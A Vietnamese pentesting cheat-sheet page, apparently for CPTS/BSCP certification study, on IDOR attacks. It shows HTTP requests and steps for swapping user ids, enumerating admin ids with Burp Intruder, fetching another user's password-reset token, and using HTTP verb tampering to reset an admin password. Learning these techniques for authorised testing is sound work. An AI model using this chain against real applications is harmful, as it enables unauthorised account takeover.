---
title: "IDOR"
description: "Đổi id phía client để đọc dữ liệu người khác, dò id admin, lấy token reset password"
track: [cpts, bscp]
phase: [privesc]
then: [xxe]
updated: 2026-12-22
---
## Nhận biết

- Đọc JavaScript của trang: request lấy id thẳng từ phía client (cookie, tham số) rồi ghép vào API.

```js
fetch(`/api.php/user/${$.cookie("uid")}`, { method: 'GET' })
```

- Giữ nguyên session, chỉ đổi id sang của người khác. Nhận được dữ liệu của user khác → có IDOR.

```http
GET /api.php/user/1 HTTP/1.1
Cookie: PHPSESSID=MY_SESSION; uid=1
```

## Dò id admin bằng Intruder

- Gửi request `GET /api.php/user/§id§` sang Intruder, payload là dãy số.
- Grep `admin` trong response để lọc nhanh id có quyền admin.

## Lấy token reset password của user khác

Tìm trong JS chức năng đổi mật khẩu: token lấy từ API theo id ở client, rồi gửi kèm request reset.

```js
fetch(`/api.php/token/${$.cookie("uid")}`)
// rồi POST /reset.php với uid, token, password
```

Đổi id ở endpoint token → server trả token của user khác:

```http
GET /api.php/token/1 HTTP/1.1
```

> Token lộ qua API nhưng `/reset.php` có thể vẫn chặn (`Access Denied`) khi uid không khớp session. Thử HTTP verb tampering ở mục dưới.
{: .warn}

## Lách kiểm tra bằng HTTP verb tampering

Đổi method của request (vd. chuyển tham số từ body POST lên URL) để xem server có xử lý khác với luồng frontend mong đợi không.

```http
GET /reset.php?uid=ADMIN_UID&token=ADMIN_TOKEN&password=NEW_PASSWORD HTTP/1.1
```

Thành công thì đăng nhập lại bằng mật khẩu mới để kiểm tra.
